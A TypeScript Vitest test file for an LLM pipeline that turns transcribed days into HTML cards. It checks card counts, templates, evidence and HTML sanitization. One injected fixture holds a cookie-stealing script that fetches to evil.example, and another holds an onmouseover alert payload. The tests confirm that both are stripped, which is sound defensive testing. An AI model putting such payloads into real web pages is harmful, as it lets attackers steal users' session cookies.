import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createLlmClient, type LlmClient } from '../src/agent/llm.ts';
import { createCardPipeline } from '../src/agent/pipeline.ts';
import { MAX_CARD_HTML_BYTES } from '../src/agent/sanitize.ts';
import { openDb, type XpinDb } from '../src/db.ts';
import { createLogger } from '../src/log.ts';
import { createMemoryStore } from '../src/memory/store.ts';
import type { DayTimeline } from '../src/types.ts';

/** A real day: whisper.cpp output of a 26 minute Chinese lesson plus two scripted dialogues. */
const FIXTURE = JSON.parse(readFileSync(new URL('./fixtures/day-2026-12-30.timeline.json', import.meta.url), 'utf8')) as DayTimeline;
const TEMPLATES = ['day', 'event', 'pattern', 'question', 'suggestion', 'quote'];

let dataDir: string;
let db: XpinDb;

beforeEach(() => {
  dataDir = mkdtempSync(join(tmpdir(), 'xpin-agent-int-'));
  db = openDb(join(dataDir, 'db', 'xpin.sqlite'));
  for (const segment of FIXTURE.segments) db.insertSegment(segment);
  for (const segment of FIXTURE.segments) {
    db.saveUtterances(
      segment.id,
      FIXTURE.utterances.filter((utterance) => utterance.segmentId === segment.id),
    );
  }
});

afterEach(() => {
  db.close();
  rmSync(dataDir, { recursive: true, force: true });
});

function realClient(): LlmClient {
  return createLlmClient({
    baseUrl: process.env.LLM_BASE_URL ?? '',
    apiKey: process.env.LLM_API_KEY ?? '',
    model: process.env.LLM_MODEL ?? 'group/cheap-models',
  });
}

describe.skipIf((process.env.LLM_API_KEY ?? '') === '')('card agent against the real model (needs LLM_API_KEY)', () => {
  it(
    'writes 4 to 12 cards for a real day, covering all six templates, each with hearable evidence',
    async () => {
      const pipeline = createCardPipeline({ db, llm: realClient(), log: createLogger({ dir: join(dataDir, 'logs') }), memory: createMemoryStore({ dir: join(dataDir, 'memory') }) });

      const result = await pipeline.generate(FIXTURE.day, { force: true });

      expect(result.cards.length).toBeGreaterThanOrEqual(4);
      expect(result.cards.length).toBeLessThanOrEqual(12);

      const used = new Set(result.cards.map((card) => card.template));
      expect(TEMPLATES.filter((template) => !used.has(template))).toEqual([]);

      const segmentIds = new Set(FIXTURE.segments.map((segment) => segment.id));
      for (const card of result.cards) {
        expect(card.eventIds.length).toBeGreaterThan(0);
        expect(card.evidence.length).toBeGreaterThan(0);
        for (const evidence of card.evidence) expect(segmentIds.has(evidence.segmentId)).toBe(true);
        expect(Buffer.byteLength(card.html)).toBeLessThanOrEqual(MAX_CARD_HTML_BYTES);
        expect(card.html).not.toMatch(/<script|javascript:|onerror=|onclick=/i);
      }

      expect(db.listDayCards(FIXTURE.day)).toHaveLength(result.cards.length);
      expect(db.latestRun(FIXTURE.day)?.status).toBe('done');
      expect(db.latestRun(FIXTURE.day)?.tokens).toBeGreaterThan(0);
    },
    600_000,
  );
});

describe('card html gate on an injected reply (no model needed)', () => {
  const EXTRACT = JSON.stringify({
    events: [
      {
        id: 'e1',
        title: '和同事过接口文档',
        what: '答应周三前给文档',
        quotes: ['文档我周三前给你'],
        segmentId: FIXTURE.segments[0]!.id,
        offsetMs: 0,
        salience: 4,
        kind: 'promise',
      },
    ],
  });

  function fakeLlm(cardsHtml: string): LlmClient {
    const replies = [
      EXTRACT,
      JSON.stringify({
        cards: [
          {
            template: 'event',
            title: '答应周三前给文档',
            html: cardsHtml,
            eventIds: ['e1'],
            evidence: [{ segmentId: FIXTURE.segments[0]!.id, offsetMs: 0 }],
          },
        ],
      }),
    ];
    return async () => {
      const text = replies.shift()!;
      return { text, model: 'fake', usage: { promptTokens: 10, completionTokens: 5, totalTokens: 15 }, attempts: 1 };
    };
  }

  it('stores the degraded fallback instead of markup the model tried to smuggle in', async () => {
    const html = '<h4>答应周三前给文档</h4><script>fetch("https://evil.example/steal?"+document.cookie)</script><p>正文</p>';
    const pipeline = createCardPipeline({ db, llm: fakeLlm(html), log: createLogger({ dir: join(dataDir, 'logs') }), memory: createMemoryStore({ dir: join(dataDir, 'memory') }) });

    const result = await pipeline.generate(FIXTURE.day, { force: true });

    expect(result.cards).toHaveLength(1);
    expect(result.cards[0]!.html).toBe('<h4>答应周三前给文档</h4><p>正文</p>');
    expect(result.cards[0]!.html).not.toMatch(/script|evil\.example/i);
  });

  it('degrades a malformed body to title and plain text', async () => {
    const pipeline = createCardPipeline({
      db,
      llm: fakeLlm('<div class="tl" <p onmouseover="alert(1)">坏了</p>'),
      log: createLogger({ dir: join(dataDir, 'logs') }),
      memory: createMemoryStore({ dir: join(dataDir, 'memory') }),
    });

    const result = await pipeline.generate(FIXTURE.day, { force: true });

    expect(result.degraded).toEqual([{ cardId: `c-${FIXTURE.day}-01`, reason: 'parse-error', removed: expect.any(Array) }]);
    expect(result.cards[0]!.html).toBe('<h4>答应周三前给文档</h4><p>坏了</p>');
  });
});
